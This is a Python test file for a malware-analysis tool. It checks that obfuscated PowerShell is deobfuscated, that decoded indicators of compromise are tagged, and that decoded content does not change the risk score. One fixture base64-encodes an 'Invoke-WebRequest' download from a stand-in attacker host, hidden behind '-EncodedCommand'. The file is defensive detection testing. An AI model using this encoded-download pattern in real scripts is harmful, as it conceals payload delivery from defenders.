from __future__ import annotations

from pathlib import Path

from malguard.analyzers.script.analyzer import ScriptAnalyzer
from malguard.analyzers.deobfuscation import DeobfuscationEngine
from malguard.risk.engine import risk_engine
from malguard.security_intelligence.pipeline import SecurityIntelligenceService


def test_script_analyzer_attaches_deobfuscation(tmp_path: Path):
    p = tmp_path / "sample.ps1"
    import base64
    enc = base64.b64encode("Write-Host 'hi'".encode("utf-16le")).decode()
    p.write_text(f"powershell -EncodedCommand {enc}", encoding="utf-8")
    res = ScriptAnalyzer().analyze(p)
    assert isinstance(res.deobfuscation, dict)
    assert res.deobfuscation.get("obfuscation_detected") is True
    assert res.deobfuscation.get("original_content_preserved") is True


def test_decoded_iocs_provenance_in_si_pipeline(tmp_path: Path):
    p = tmp_path / "sample.ps1"
    import base64
    payload = "Invoke-WebRequest http://evil.example/payload"
    enc = base64.b64encode(payload.encode("utf-16le")).decode()
    p.write_text(f"powershell -EncodedCommand {enc}", encoding="utf-8")
    deob = DeobfuscationEngine().deobfuscate_file(p, file_type="script").to_dict()
    svc = SecurityIntelligenceService()
    si = svc.analyze(
        analysis_id="A-1",
        file_sha256="0" * 64,
        file_type="script",
        storage_path=str(p),
        features={},
        ml_result=None,
        baseline_risk_result=risk_engine.compute({}, None),
        deobfuscation_result=deob,
    )
    iocs = si.evidence_store.to_dict().get("evidence", []) if si.evidence_store else []
    decoded = [e for e in iocs if e.get("finding_type") == "ioc_extracted" and "decoded" in (e.get("tags") or [])]
    assert decoded, "expected decoded-content IOC evidence"
    assert any("decoded_content_only" in (e.get("limitations") or []) for e in decoded)


def test_decoded_content_does_not_change_risk_score():
    baseline = risk_engine.compute({"file_type": "script"}, None)
    with_deob = risk_engine.compute(
        {"file_type": "script", "deobfuscation_status": "success", "deobfuscation_obfuscation_detected": True},
        None,
    )
    assert baseline.score == with_deob.score
    assert baseline.level == with_deob.level
